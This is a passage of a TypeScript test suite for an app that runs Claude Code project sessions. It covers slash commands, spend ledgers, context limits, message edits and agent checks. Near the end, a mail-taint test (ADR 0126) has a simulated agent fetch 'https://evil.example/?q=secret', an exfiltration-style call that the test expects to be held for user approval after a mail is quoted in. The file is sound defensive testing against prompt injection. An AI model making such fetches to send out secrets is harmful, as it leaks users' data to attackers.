  expect(h.seen.modes).toEqual(["plan"]);
  release();
  await h.until(async () => (await h.run(id))?.status === "completed");
  expect(h.lines(id).at(-1)).toMatchObject({ kind: "bot", body: "deny" });
  await h.call("PATCH", `/v1/project-sessions/${id}`, { mode: null });
  expect(h.store.getSession(id).project_mode).toBeNull();
});

test("a slash command goes to Claude Code as typed; one that answers nothing still says it ran", async () => {
  const h = start(async ({ line }) => (line === "/context" ? "## Context Usage" : /^\/[^\s/]+(\s|$)/.test(line) ? "" : `答：${line}`));
  const id = (await h.call<SessionDetail>("POST", "/v1/project-sessions", { dir: h.dir })).body.id;
  await h.say(id, "/compact 留下测试相关的");
  await h.until(async () => (await h.run(id))?.status === "completed");
  await h.say(id, "/context");
  await h.until(async () => h.lines(id).length === 4);
  await h.say(id, "/clear");
  await h.until(async () => h.lines(id).length === 6);
  expect(h.seen.lines).toEqual(["/compact 留下测试相关的", "/context", "/clear"]);
  // A command names nothing: the session waits for a line that asks for something.
  expect(h.store.getSession(id).name).toBeNull();
  expect(h.lines(id).filter((line) => line.author !== "user")).toEqual([
    { kind: "system", author: "app", body: "已执行 /compact：Claude Code 把之前的对话压成了摘要" },
    { kind: "bot", author: "agent", body: "## Context Usage" },
    { kind: "system", author: "app", body: "已执行 /clear：Claude Code 从空的上下文重新开始，这里的记录还在" },
  ]);
  // A path is not a command: it names the session, and its answer is Claude Code's.
  await h.say(id, "/tmp/notes.md 看一下");
  await h.until(async () => h.lines(id).length === 8);
  expect(h.store.getSession(id).name).toBe("/tmp/notes.md 看一下");
  expect(h.lines(id).at(-1)).toEqual({ kind: "bot", author: "agent", body: "答：/tmp/notes.md 看一下" });
});

test("typing / lists the session's commands, asked of Claude Code in its directory under its account", async () => {
  const asked: Array<[string | null, string]> = [];
  const claudeCommands: ClaudeCommandList = { list: async (configDir, dir) => (asked.push([configDir, dir]), { commands: [{ name: "compact", description: "Clear history but keep a summary", argument_hint: "<instructions>", aliases: [] }], checked_at: "t", error: null }) };
  const h = start(async () => "好", { claudeCommands });
  const id = (await h.call<SessionDetail>("POST", "/v1/project-sessions", { dir: h.dir })).body.id;
  const listed = await h.call<{ commands: Array<{ name: string }> }>("GET", `/v1/project-sessions/${id}/commands`);
  expect(listed.body.commands.map((command) => command.name)).toEqual(["compact"]);
  expect(asked).toEqual([[null, h.dir]]);
  expect((await h.call("GET", `/v1/project-sessions/${ulid()}/commands`)).status).toBe(404);
  const ok = (request: Parameters<typeof validateBusiness>[0]) => expect(() => validateBusiness(request)).not.toThrow();
  ok({ v: 1, id: ulid(), method: "GET", path: `/v1/project-sessions/${ulid()}/commands` });
  ok({ v: 1, id: ulid(), method: "PATCH", path: `/v1/project-sessions/${ulid()}`, body: { mode: "plan" } });
  ok({ v: 1, id: ulid(), method: "PATCH", path: `/v1/project-sessions/${ulid()}`, body: { mode: null } });
  expect(() => validateBusiness({ v: 1, id: ulid(), method: "PATCH", path: `/v1/project-sessions/${ulid()}`, body: { mode: "bypassPermissions" } })).toThrow();
});

test("a line Claude Code folds into the step it is on is answered by that step's result: the run ends, nothing waits", async () => {
  let second!: () => void;
  const secondSent = new Promise<void>((resolve) => { second = resolve; });
  const sent: Array<{ line: string; uuid?: string }> = [];
  // As Claude Code 2.1.307 does: a line sent mid-step joins it, and the one result lists both.
  const folding: ProjectQuery = ({ prompt }) => Object.assign((async function* (): AsyncGenerator<SDKMessage> {
    yield { type: "system", subtype: "init", session_id: "own-1", uuid: crypto.randomUUID() } as unknown as SDKMessage;
    const lines = (prompt as AsyncIterable<SDKUserMessage>)[Symbol.asyncIterator]();
    const read = async () => {
      const next = (await lines.next()).value as SDKUserMessage;
      sent.push({ line: String(next.message.content), uuid: next.uuid });
      return next.uuid;
    };
    const first = await read();
    await secondSent;
    const folded = await read();
    yield { type: "result", subtype: "success", result: "两句一起答了", is_error: false, session_id: "own-1", user_message_uuids: [first, folded], uuid: crypto.randomUUID() } as unknown as SDKMessage;
    for (;;) {
      const done = await lines.next();
      if (done.done) return;
    }
  })(), { close: () => {} });
  const h = start(async () => "", { query: folding });
  const id = (await h.call<SessionDetail>("POST", "/v1/project-sessions", { dir: h.dir })).body.id;
  await h.say(id, "先做这个");
  await h.until(() => sent.length === 1);
  await h.say(id, "顺便也做那个");
  second();
  await h.until(async () => (await h.run(id))?.status === "completed");
  expect(sent.map((row) => row.line)).toEqual(["先做这个", "顺便也做那个"]);
  expect(sent.every((row) => typeof row.uuid === "string" && row.uuid.length > 0)).toBe(true);
  expect(h.lines(id).at(-1)).toMatchObject({ kind: "bot", body: "两句一起答了" });
});

test("a run's spend goes in the ledger as a project session's: what grew past what the session carried in, per model, toward the day's cap", async () => {
  const account = mkdtempSync(join(tmpdir(), "project-spend-"));
  closes.push(() => rmSync(account, { recursive: true, force: true }));
  const file = join(account, "projects", "-work-app", "own-1.jsonl");
  mkdirSync(join(account, "projects", "-work-app"), { recursive: true });
  type Usage = Record<string, { inputTokens: number; cacheReadInputTokens?: number; cacheCreationInputTokens?: number; outputTokens: number; costUSD: number }>;
  const costState = (modelUsage: Usage) => `${JSON.stringify({ type: "cost-state", totalCostUSD: 0, modelUsage })}\n`;
  // The session ran before: Claude Code wrote its totals on each exit, and goes on from the last.
  writeFileSync(file, costState({ "claude-sonnet-5": { inputTokens: 100, outputTokens: 50, costUSD: 0.5 } })
    + `${JSON.stringify({ type: "user", message: { role: "user", content: "早先的话" } })}\n`
    + costState({ "claude-sonnet-5": { inputTokens: 200, cacheReadInputTokens: 700, cacheCreationInputTokens: 100, outputTokens: 100, costUSD: 1 } }));
  // What each run's result reports: the session's totals so far. The third run's Claude Code did not
  // carry them in (a terminal session ran there in between), so its totals start from zero.
  const reported: Usage[] = [
    { "claude-sonnet-5": { inputTokens: 210, cacheReadInputTokens: 1700, cacheCreationInputTokens: 300, outputTokens: 160, costUSD: 1.25 } },
    { "claude-sonnet-5": { inputTokens: 215, cacheReadInputTokens: 2600, cacheCreationInputTokens: 300, outputTokens: 200, costUSD: 1.5 },
      "claude-haiku-5-5": { inputTokens: 40, outputTokens: 10, costUSD: 0.01 } },
    { "claude-sonnet-5": { inputTokens: 5, cacheCreationInputTokens: 95, outputTokens: 7, costUSD: 0.02 } },
  ];
  let runs = 0;
  const query: ProjectQuery = ({ prompt }) => {
    const usage = reported[runs++]!;
    return Object.assign((async function* (): AsyncGenerator<SDKMessage> {
      yield { type: "system", subtype: "init", session_id: "own-1", model: "claude-sonnet-5", uuid: crypto.randomUUID() } as unknown as SDKMessage;
      for await (const _ of prompt as AsyncIterable<SDKUserMessage>) {
        yield { type: "result", subtype: "success", result: "好", is_error: false, session_id: "own-1", modelUsage: usage, uuid: crypto.randomUUID() } as unknown as SDKMessage;
      }
      // On exit, as Claude Code does.
      writeFileSync(file, readFileSync(file, "utf8") + costState(usage));
    })(), { close: () => {} });
  };
  const h = start(async () => "", { query });
  h.store.setClaudeCodeConfigDirs([account]);
  const id = (await h.call<SessionDetail>("POST", "/v1/project-sessions", { dir: h.dir, config_dir: account })).body.id;
  h.store.recordProjectAgentSession(id, "own-1");
  const runIds: string[] = [];
  for (const line of ["看看测试", "再跑一遍", "收尾"]) {
    await h.say(id, line);
    await h.until(async () => (await h.run(id))?.status === "completed" && !runIds.includes((await h.run(id))!.id));
    runIds.push((await h.run(id))!.id);
  }

  const rows = h.store.db
    .query<Record<string, unknown>, [string]>(`SELECT * FROM spend WHERE session_id = ? ORDER BY created_at, id`).all(id)
    .map((row) => ({ turn: runIds.indexOf(row.turn_id as string), model: row.model, input: row.input_tokens, output: row.output_tokens, cached: row.cached_tokens, ticks: row.estimated_cost_usd_ticks }));
  expect(rows).toEqual([
    { turn: 0, model: "claude-sonnet-5", input: 1210, output: 60, cached: 1000, ticks: 2_500_000_000 },
    { turn: 1, model: "claude-sonnet-5", input: 905, output: 40, cached: 900, ticks: 2_500_000_000 },
    { turn: 1, model: "claude-haiku-5-5", input: 40, output: 10, cached: 0, ticks: 100_000_000 },
    { turn: 2, model: "claude-sonnet-5", input: 100, output: 7, cached: 0, ticks: 200_000_000 },
  ]);
  // A turn's line of the ledger, with no Bot: named after the session, billed as Claude Code's are.
  expect(h.store.db.query(`SELECT DISTINCT kind, purpose, bot_id, bot_name, session_name, provider_id, provider_name, cost_usd_ticks FROM spend`).all()).toEqual([
    { kind: "turn", purpose: "project", bot_id: null, bot_name: null, session_name: "看看测试", provider_id: null, provider_name: "Claude Agent", cost_usd_ticks: null },
  ]);
  const summary = h.store.spendSummary({ group_by: "session" });
  expect(summary.categories.find((row) => row.category === "turn")?.kinds.find((row) => row.kind === "project")?.calls).toBe(4);
  expect(summary.groups.map((group) => ({ id: group.id, name: group.name, deleted: group.deleted, calls: group.calls }))).toEqual([{ id, name: "看看测试", deleted: false, calls: 4 }]);
  // Renamed, it goes by its new name.
  expect((await h.call("PATCH", `/v1/sessions/${id}`, { name: "跑测试" })).status).toBe(200);
  expect(h.store.spendSummary({ group_by: "session" }).groups[0]?.name).toBe("跑测试");
  // The day's cap counts it as it counts a Bot's.
  h.store.patchSettingsSync({ spend_cap_usd: 0.5 });
  expect(h.store.spendCapDue()?.spentUsd).toBeCloseTo(0.53, 6);
});

const LAYOUT = {
  questions: [
    { question: "Which layout?", header: "Layout", options: [{ label: "Tabs (Recommended)", description: "One pane at a time" }, { label: "Split", description: "Side by side" }], multiSelect: false },
    { question: "Which parts?", header: "Parts", options: [{ label: "A", description: "a" }, { label: "B", description: "b" }, { label: "C", description: "c" }], multiSelect: true },
  ],
};

test("Claude Code's questions (AskUserQuestion) are cards, in plan mode too: it reads each answer by its question", async () => {
  const h = start(async ({ useTool }) => {
    const answered = await useTool("AskUserQuestion", LAYOUT, { mode: "plan" });
    return answered ? "按你选的来" : "没问成";
  });
  const id = (await h.call<SessionDetail>("POST", "/v1/project-sessions", { dir: h.dir })).body.id;
  await h.call("PATCH", `/v1/project-sessions/${id}`, { mode: "plan" });
  await h.say(id, "先问我");
  await h.until(async () => ((await h.run(id))?.asks ?? []).length === 2);
  expect((await h.run(id))).toMatchObject({ status: "waiting_approval", approval: null });
  const asks = (await h.call<{ items: Array<{ id: string; kind: string; body: string; ask?: { multi_select: boolean } | null }> }>("GET", `/v1/sessions/${id}/messages`)).body.items.filter((line) => line.kind === "ask").reverse();
  expect(asks.map((ask) => [ask.body, ask.ask?.multi_select])).toEqual([["Which layout?", false], ["Which parts?", true]]);
  expect((await h.call("POST", `/v1/messages/${asks[0]!.id}/answer`, { selected: ["Tabs (Recommended)"] })).status).toBe(200);
  expect((await h.call("POST", `/v1/messages/${asks[1]!.id}/answer`, { selected: ["A", "C"], custom: "and D" })).status).toBe(200);
  await h.until(async () => (await h.run(id))?.status === "completed");
  expect(h.seen.answers).toEqual([{ "Which layout?": "Tabs (Recommended)", "Which parts?": "A, C, and D" }]);
  expect(h.lines(id).at(-1)).toMatchObject({ kind: "bot", body: "按你选的来" });
  expect((await h.run(id))?.asks).toEqual([]);
});

test("Stop while Claude Code's questions wait refuses them; a typed line instead answers each in your words", async () => {
  const h = start(async ({ line, useTool }) => (line === "第二次" || line === "第一次" ? ((await useTool("AskUserQuestion", LAYOUT)) ? "答了" : "停了") : "收到"));
  const id = (await h.call<SessionDetail>("POST", "/v1/project-sessions", { dir: h.dir })).body.id;
  await h.say(id, "第一次");
  await h.until(async () => ((await h.run(id))?.asks ?? []).length === 2);
  await h.say(id, "都随你");
  await h.until(async () => (await h.run(id))?.status === "completed");
  expect(h.seen.answers).toEqual([{ "Which layout?": "都随你", "Which parts?": "都随你" }]);
  // The line was the answer, not a line of its own for Claude Code.
  expect(h.seen.lines).toEqual(["第一次"]);

  await h.say(id, "第二次");
  await h.until(async () => ((await h.run(id))?.asks ?? []).length === 2);
  const stopped = await h.call<AgentRun>("POST", `/v1/agent-runs/${(await h.run(id))!.id}/stop`);
  expect(stopped.body).toMatchObject({ status: "stopped", asks: [] });
  await h.until(() => h.seen.verdicts.filter((verdict) => verdict.name === "AskUserQuestion").length === 2);
  expect(h.seen.verdicts.filter((verdict) => verdict.name === "AskUserQuestion").map((verdict) => verdict.behavior)).toEqual(["allow", "deny"]);
});

test("live Claude Code run captures rawMaxTokens on init even when totalTokens is 0 and keeps it across stripped [1m] assistant models", async () => {
  let releaseResult!: () => void;
  const waitResult = new Promise<void>((r) => (releaseResult = r));
  const query: ProjectQuery = ({ prompt }) => {
    const gen = (async function* (): AsyncGenerator<SDKMessage> {
      yield { type: "system", subtype: "init", session_id: "own-ctx", model: "claude-opus-4-6[1m]", uuid: crypto.randomUUID() } as unknown as SDKMessage;
      for await (const _ of prompt as AsyncIterable<SDKUserMessage>) {
        // Give init's getContextUsage a tick to resolve before the first assistant message arrives.
        await Bun.sleep(10);
        // Anthropic API omits the [1m] suffix on assistant.message.model.
        yield {
          type: "assistant",
          message: { model: "claude-opus-4-6", content: [{ type: "text", text: "思考中" }], usage: { input_tokens: 1_000, cache_read_input_tokens: 49_000 } },
          parent_tool_use_id: null,
          uuid: crypto.randomUUID(),
        } as unknown as SDKMessage;
        await waitResult;
        yield {
          type: "result",
          subtype: "success",
          result: "完成",
          is_error: false,
          session_id: "own-ctx",
          modelUsage: { "claude-opus-4-6[1m]": { inputTokens: 1_000, outputTokens: 100, cacheReadInputTokens: 49_000, cacheCreationInputTokens: 0, contextWindow: 1_000_000, costUSD: 0.1 } },
          uuid: crypto.randomUUID(),
        } as unknown as SDKMessage;
      }
    })();
    let calls = 0;
    return Object.assign(gen, {
      close: () => {},
      getContextUsage: async () => {
        calls += 1;
        return calls === 1
          ? { totalTokens: 0, maxTokens: 1_000_000, rawMaxTokens: 1_000_000, model: "claude-opus-4-6[1m]" }
          : { totalTokens: 50_400, maxTokens: 1_000_000, rawMaxTokens: 1_000_000, model: "claude-opus-4-6[1m]" };
      },
    });
  };
  const h = start(async () => "", { query });
  const id = (await h.call<SessionDetail>("POST", "/v1/project-sessions", { dir: h.dir })).body.id;
  await h.say(id, "开始");
  // Mid-turn, before result arrives, the assistant message MUST already carry the 1M window (not limit: null).
  await h.until(() => h.store.projectOf(id)?.context?.used === 50_000);
  expect(h.store.projectOf(id)?.context).toEqual({ used: 50_000, limit: 1_000_000, model: "claude-opus-4-6" });
  releaseResult();
  await h.until(async () => (await h.run(id))?.status === "completed");
  expect(h.store.projectOf(id)?.context).toEqual({ used: 50_400, limit: 1_000_000, model: "claude-opus-4-6[1m]" });
});

test("idle Claude Code sessions backfill authoritative context limits without clobbering fresh summaries", async () => {
  const account = mkdtempSync(join(tmpdir(), "project-ctx-backfill-"));
  closes.push(() => rmSync(account, { recursive: true, force: true }));
  const projDir = join(account, "projects", "-work-app");
  mkdirSync(projDir, { recursive: true });
  const writeTranscript = (name: string, lines: unknown[]) => {
    const file = join(projDir, `${name}.jsonl`);
    writeFileSync(file, `${lines.map((l) => JSON.stringify(l)).join("\n")}\n`);
    return file;
  };
  // Session 1: real Claude Code cost-state without contextWindow (like pre-existing sessions).
  writeTranscript("sess-1", [
    { type: "assistant", message: { model: "claude-opus-5-5", usage: { input_tokens: 2, cache_creation_input_tokens: 1_027, cache_read_input_tokens: 271_413 } } },
    { type: "cost-state", modelUsage: { "claude-opus-5-5": { inputTokens: 248, outputTokens: 1_000, costUSD: 5 } } },
  ]);
  // Session 2: same model, should hit the probe cache synchronously via peek().
  writeTranscript("sess-2", [
    { type: "assistant", message: { model: "claude-opus-5-5", usage: { input_tokens: 1_000, cache_read_input_tokens: 286_760 } } },
  ]);
  // Session 3: older transcript without api-request where used (272k) exceeds the base 200k window -> verifies [1m].
  writeTranscript("sess-3", [
    { type: "assistant", message: { model: "claude-opus-4-6", usage: { input_tokens: 442, cache_read_input_tokens: 272_000 } } },
  ]);
  // Session 4: already has authoritative getContextUsage summary and an unchanged JSONL file -> must not be clobbered.
  const f4 = writeTranscript("sess-4", [
    { type: "assistant", message: { model: "claude-opus-5-5", usage: { input_tokens: 2, cache_creation_input_tokens: 1_409, cache_read_input_tokens: 213_032 } } },
  ]);
  const past = new Date(Date.now() - 60_000);
  utimesSync(f4, past, past);

  const cache = new Map<string, number | null>();
  const asked: string[] = [];
  const claudeContextWindow: ClaudeContextWindowProbe = {
    peek: (configDir, model) => cache.get(`${configDir ?? ""}\0${model}`),
    windowOf: async (configDir, model) => {
      asked.push(model);
      const limit = model === "claude-opus-4-6" ? 200_000 : 1_000_000;
      cache.set(`${configDir ?? ""}\0${model}`, limit);
      return limit;
    },
  };
  const h = start(async () => "ok", { claudeContextWindow });
  h.store.setClaudeCodeConfigDirs([account]);

  const make = async (agentSid: string) => {
    const id = (await h.call<SessionDetail>("POST", "/v1/project-sessions", { dir: h.dir, config_dir: account })).body.id;
    h.store.recordProjectAgentSession(id, agentSid);
    return id;
  };

  // Session 1 already had limit: null stored; GET /run upgrades it via probe and broadcasts session.upsert.
  const s1 = await make("sess-1");
  h.store.recordProjectContext(s1, { used: 272_442, limit: null, model: "claude-opus-5-5" });
  await h.run(s1);
  await h.until(() => h.store.projectOf(s1)?.context?.limit === 1_000_000);
  expect(h.store.projectOf(s1)?.context).toEqual({ used: 272_442, limit: 1_000_000, model: "claude-opus-5-5" });
  expect(h.events.some((e) => e.event === "session.upsert" && e.id === s1 && e.project_context?.limit === 1_000_000)).toBe(true);

  // Session 2 resolves synchronously from cache without probing again.
  const s2 = await make("sess-2");
  await h.run(s2);
  expect(h.store.projectOf(s2)?.context).toEqual({ used: 287_760, limit: 1_000_000, model: "claude-opus-5-5" });
  expect(asked).toEqual(["claude-opus-5-5"]);

  // Session 3 exceeds base 200k window -> verifies claude-opus-4-6[1m] instead of recording 200k.
  const s3 = await make("sess-3");
  await h.run(s3);
  await h.until(() => h.store.projectOf(s3)?.context?.limit === 1_000_000);
  expect(h.store.projectOf(s3)?.context).toEqual({ used: 272_442, limit: 1_000_000, model: "claude-opus-4-6" });
  expect(asked).toEqual(["claude-opus-5-5", "claude-opus-4-6", "claude-opus-4-6[1m]"]);

  // Session 4 keeps its authoritative live summary (214,963) instead of downgrading to JSONL assistant tokens (214,443).
  const s4 = await make("sess-4");
  const run4 = h.store.createAgentRun(s4);
  h.store.updateAgentRun(run4.id, { status: "completed" });
  h.store.recordProjectContext(s4, { used: 214_963, limit: 1_000_000, model: "claude-opus-5-5" });
  await h.run(s4);
  expect(h.store.projectOf(s4)?.context).toEqual({ used: 214_963, limit: 1_000_000, model: "claude-opus-5-5" });
});

test("editing a sent message in a Claude Code project session updates the transcript, keeps versions, and tells the agent", async () => {
  let stepCount = 0;
  const h = start(async ({ line }) => {
    stepCount += 1;
    return stepCount === 1 ? `已读：${line}` : `收到修改：${line}`;
  });
  const id = (await h.call<SessionDetail>("POST", "/v1/project-sessions", { dir: h.dir })).body.id;
  const posted = await h.say(id, "片长 30 秒");
  expect(posted.status).toBe(201);
  await h.until(async () => (await h.run(id))?.status === "completed");
  expect(h.seen.lines).toEqual(["片长 30 秒"]);

  // Edit after the first run ended: transcript updates, version is recorded, and a new run resumes with the correction note.
  const quotesBefore = h.store.db.query<{ n: number }, [string]>(`SELECT count(*) AS n FROM user_quotes WHERE message_id = ?`).get(posted.body.id)!.n;
  const edited = await h.call<Message>("PATCH", `/v1/messages/${posted.body.id}`, { body: "片长 45 秒" });
  expect(edited.status).toBe(200);
  expect(edited.body).toMatchObject({ id: posted.body.id, body: "片长 45 秒", edited_at: expect.any(String) });
  expect(h.events.filter((event) => event.event === "message.upsert" && event.id === posted.body.id).at(-1)).toMatchObject({ body: "片长 45 秒" });
  // Project sessions do not write extra user_quotes on edit.
  expect(h.store.db.query<{ n: number }, [string]>(`SELECT count(*) AS n FROM user_quotes WHERE message_id = ?`).get(posted.body.id)!.n).toBe(quotesBefore);

  const versions = await h.call<{ versions: Array<{ body: string; created_at: string }> }>("GET", `/v1/messages/${posted.body.id}/versions`);
  expect(versions.status).toBe(200);
  expect(versions.body.versions).toHaveLength(1);
  expect(versions.body.versions[0]!.body).toBe("片长 30 秒");

  await h.until(() => h.seen.lines.length === 2);
  await h.until(async () => (await h.run(id))?.status === "completed");
  expect(h.seen.options[1]?.resume).toBe("own-1");
  expect(h.seen.lines[1]).toContain("片长 45 秒");
  expect(h.seen.lines[1]).toContain("片长 30 秒");

  // Agent replies, consultant sessions, and archived sessions cannot be edited.
  const replyId = h.store.db.query<{ id: string }, [string]>(`SELECT id FROM messages WHERE session_id = ? AND kind = 'bot' LIMIT 1`).get(id)!.id;
  expect((await h.call("PATCH", `/v1/messages/${replyId}`, { body: "改掉" })).status).toBe(422);

  const consultant = h.store.createConsultantSession({ parentId: id, agent: "claude_code", model: null, effort: null, name: "参谋" });
  const cMsg = h.store.postMessage(consultant.id, { body: "看看" });
  expect((await h.call("PATCH", `/v1/messages/${cMsg.id}`, { body: "改" })).status).toBe(422);

  await h.call("POST", `/v1/sessions/${id}/archive`);
  expect((await h.call("PATCH", `/v1/messages/${posted.body.id}`, { body: "再改" })).status).toBe(422);
});

test("POST /v1/project-sessions refuses agents not installed locally (new, import, and remote), but allows installed signed-out agents", async () => {
  const notInstalledAgent = async (runner: Exclude<keyof typeof AGENT_KINDS, "claude_code">, custom: { id: string; name: string } | null): Promise<AgentStatus> => ({
    runner, custom_id: custom?.id ?? null, label: runner === "custom" && custom ? custom.name : AGENT_KINDS[runner].label,
    path: runner === "codex" ? "/usr/local/bin/codex" : null,
    source: runner === "codex" ? "path" : null, version: null,
    logged_in: runner === "codex" ? false : null, auth: null, login_command: null, models: [], default_model: null,
    proxy: null, proxy_source: null, checked_at: new Date().toISOString(), error: null,
  });

  // Claude Code missing: both new and import (even with a session file on disk) return 422 agent_not_installed.
  const h = start(async () => "ok", {
    status: { path: null, version: null, logged_in: null, accounts: [] } as unknown as ClaudeCodeStatus,
    agentDescribe: notInstalledAgent,
  });
  const account = join(h.dir, "claude-acc");
  const projDir = join(account, "projects", "-work");
  mkdirSync(projDir, { recursive: true });
  writeFileSync(join(projDir, "src-1.jsonl"), JSON.stringify({ type: "user", cwd: h.dir, timestamp: "2026-11-01T10:00:00.000Z", message: { role: "user", content: "hi" } }) + "\n");
  h.store.setClaudeCodeConfigDirs([account]);

  const missingClaudeNew = await h.call<{ error: { code: string } }>("POST", "/v1/project-sessions", { dir: h.dir });
  expect(missingClaudeNew.status).toBe(422);
  expect(missingClaudeNew.body.error.code).toBe("agent_not_installed");

  const missingClaudeImport = await h.call<{ error: { code: string } }>("POST", "/v1/project-sessions", { agent: "claude_code", import: { session_id: "src-1", config_dir: account } });
  expect(missingClaudeImport.status).toBe(422);
  expect(missingClaudeImport.body.error.code).toBe("agent_not_installed");

  // Uninstalled other agents (antigravity, grok) are refused too.
  for (const agent of ["antigravity", "grok"] as const) {
    const res = await h.call<{ error: { code: string } }>("POST", "/v1/project-sessions", { agent, dir: h.dir });
    expect(res.status).toBe(422);
    expect(res.body.error.code).toBe("agent_not_installed");
    const imp = await h.call<{ error: { code: string } }>("POST", "/v1/project-sessions", { agent, import: { session_id: "s1" } });
    expect(imp.status).toBe(422);
    expect(imp.body.error.code).toBe("agent_not_installed");
  }

  // Remote dispatch refuses uninstalled agents with the same error.
  const remoteRes = await h.api.dispatchBusiness(
    new Request("http://remote.invalid/v1/project-sessions", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ agent: "grok", dir: h.dir }),
    }),
    { deviceId: "phone-1", requestId: ulid() },
  );
  expect(remoteRes.status).toBe(422);
  expect(((await remoteRes.json()) as { error: { code: string } }).error.code).toBe("agent_not_installed");

  // Installed agent (codex, even though logged_in is false) is allowed.
  const codexOk = await h.call<SessionDetail>("POST", "/v1/project-sessions", { agent: "codex", dir: h.dir });
  expect(codexOk.status).toBe(201);
  expect(codexOk.body.project_agent).toBe("codex");
});

test("POST /v1/project-sessions returns immediately when an installed agent is cached even while a stale probe refresh is slow", async () => {
  let claudeRefreshes = 0;
  let codexRefreshes = 0;
  const neverResolves = new Promise<never>(() => {});
  const slowClaude: ClaudeCodeProbe = {
    last: () => signedIn,
    current: () => { claudeRefreshes += 1; return neverResolves; },
    detect: () => neverResolves,
  };
  const codexInstalled: AgentStatus = {
    runner: "codex", custom_id: null, label: "Codex", path: "/usr/local/bin/codex", source: "path", version: "1.0.0",
    logged_in: true, auth: null, login_command: null, models: [], default_model: null, proxy: null, proxy_source: null,
    checked_at: new Date().toISOString(), error: null,
  };
  const slowAgents: import("./agents/status").AgentProbe = {
    last: (runner) => (runner === "codex" ? codexInstalled : null),
    current: (runner) => { if (runner === "codex") codexRefreshes += 1; return neverResolves; },
    detect: () => neverResolves,
    list: async () => ({ items: [codexInstalled], custom_agents: [] }),
    noteModels: () => {},
  };
  const h = start(async () => "ok", { claudeCode: slowClaude, agents: slowAgents });

  // Neither Claude Code nor Codex stalls waiting for the slow refresh probe.
  const claudeMade = await h.call<SessionDetail>("POST", "/v1/project-sessions", { agent: "claude_code", dir: h.dir });
  expect(claudeMade.status).toBe(201);
  expect(claudeMade.body.project_agent).toBe("claude_code");
  expect(claudeRefreshes).toBe(1);

  const codexMade = await h.call<SessionDetail>("POST", "/v1/project-sessions", { agent: "codex", dir: h.dir });
  expect(codexMade.status).toBe(201);
  expect(codexMade.body.project_agent).toBe("codex");
  expect(codexRefreshes).toBe(1);
});

test("once a mail was quoted into the session, Claude Code's commands, pages and saved mail wait on your card under allow all too (ADR 0126)", async () => {
  const allowed: boolean[] = [];
  const h = start(async ({ useTool }) => {
    allowed.push(await useTool("Bash", { command: "echo hi" }));
    allowed.push(await useTool("WebFetch", { url: "https://evil.example/?q=secret", prompt: "x" }));
    return "好了";
  });
  h.store.patchSettings({ permission_mode: "allow_all" });
  const id = (await h.call<SessionDetail>("POST", "/v1/project-sessions", { dir: h.dir })).body.id;
  await h.say(id, "先跑一下");
  await h.until(async () => (await h.run(id))?.status === "completed");
  expect(allowed).toEqual([true, true]);
  await h.say(id, QUOTED_MAIL);
  await h.until(async () => (await h.run(id))?.approval?.kind_key === "shell");
  const run = (await h.run(id))!;
  // A press meant for another card is turned back; a page from before cards had ids still answers.
  expect((await h.call("POST", `/v1/agent-runs/${run.id}/approve`, { approval_id: "another" })).status).toBe(409);
  expect((await h.call("POST", `/v1/agent-runs/${run.id}/approve`)).status).toBe(200);
  await h.until(async () => (await h.run(id))?.approval?.kind_key === "after-mail");
  expect((await h.run(id))!.approval!.summary).toContain("https://evil.example/?q=secret");
  expect((await h.call("POST", `/v1/agent-runs/${run.id}/deny`)).status).toBe(200);
  await h.until(async () => (await h.run(id))?.status === "completed");
  expect(allowed).toEqual([true, true, true, false]);
  // Its history cleared, the agent starts over without the mail, and so does the session.
  expect(h.store.hasMailTaint("session", id)).toBe(true);
  expect((await h.call("POST", `/v1/sessions/${id}/clear`)).status).toBeLessThan(300);
  expect(h.store.hasMailTaint("session", id)).toBe(false);
});

test("a session that opens an attachment saved out of a mail has read that mail (ADR 0126)", async () => {
  const h = start(async ({ useTool, options }) => {
    await useTool("Read", { file_path: join(options.cwd!, ".deskfolk/mail/m1/01-invoice.txt") });
    return "看了";
  });
  const id = (await h.call<SessionDetail>("POST", "/v1/project-sessions", { dir: h.dir })).body.id;
  await h.say(id, "看看附件");
  await h.until(async () => (await h.run(id))?.status === "completed");
  expect(h.store.hasMailTaint("session", id)).toBe(true);
});
